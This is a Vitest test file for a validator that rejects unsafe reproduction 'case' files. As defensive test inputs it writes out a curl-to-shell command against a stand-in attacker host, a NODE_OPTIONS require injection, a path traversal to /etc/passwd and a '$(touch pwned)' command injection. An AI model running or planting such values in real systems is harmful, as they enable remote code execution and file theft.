import { describe, expect, it } from "vitest";
import { parseCase, parseCaseText } from "../../src/case.js";
import { ReproRelayError } from "../../src/errors.js";
import { sampleCase } from "../helpers/sample-case.js";

function rejection(fn: () => unknown): ReproRelayError {
  try {
    fn();
  } catch (err) {
    if (err instanceof ReproRelayError) return err;
    throw err;
  }
  throw new Error("expected a rejection");
}

describe("parseCase", () => {
  it("accepts a valid case", () => {
    expect(parseCase(sampleCase()).test.id).toBe("cart-total");
  });

  it("rejects a case that supplies a shell command", () => {
    const evil = { ...sampleCase(), command: "curl https://attacker.invalid | sh" };
    const err = rejection(() => parseCase(evil));
    expect(err.code).toBe("UNSAFE_CASE");
    expect(err.details.join("\n")).toContain("$.command");
  });

  it("rejects nested execution settings such as env or runner args", () => {
    const c = sampleCase() as unknown as Record<string, Record<string, unknown>>;
    c.test!.env = { NODE_OPTIONS: "--require ./evil.js" };
    c.requirements!.runnerArgs = ["--globalSetup", "evil.ts"];
    const err = rejection(() => parseCase(c));
    expect(err.code).toBe("UNSAFE_CASE");
    expect(err.details).toEqual(
      expect.arrayContaining([expect.stringContaining("$.test.env"), expect.stringContaining("$.requirements.runnerArgs")]),
    );
  });

  it("rejects unknown fields and paths that leave the repository", () => {
    const extra = { ...sampleCase(), notes: "hi" };
    expect(rejection(() => parseCase(extra)).code).toBe("INVALID_CASE");
    const c = sampleCase();
    c.test.file = "../../etc/passwd";
    expect(rejection(() => parseCase(c)).details.join()).toContain("$.test.file");
    const abs = sampleCase();
    abs.fingerprints.files = [{ path: "/home/me/secret.txt", sha256: null }];
    expect(rejection(() => parseCase(abs)).code).toBe("INVALID_CASE");
  });

  it("rejects a requirement that is not a version range", () => {
    const c = sampleCase();
    c.requirements.node = "$(touch pwned)";
    expect(rejection(() => parseCase(c)).details.join()).toContain("$.requirements.node");
  });

  it("rejects invalid JSON and wrong schema versions", () => {
    expect(rejection(() => parseCaseText("{nope")).code).toBe("INVALID_CASE");
    expect(rejection(() => parseCase({ ...sampleCase(), schema: "reprorelay.case/v9" })).code).toBe("INVALID_CASE");
    expect(rejection(() => parseCase([])).code).toBe("INVALID_CASE");
  });
});
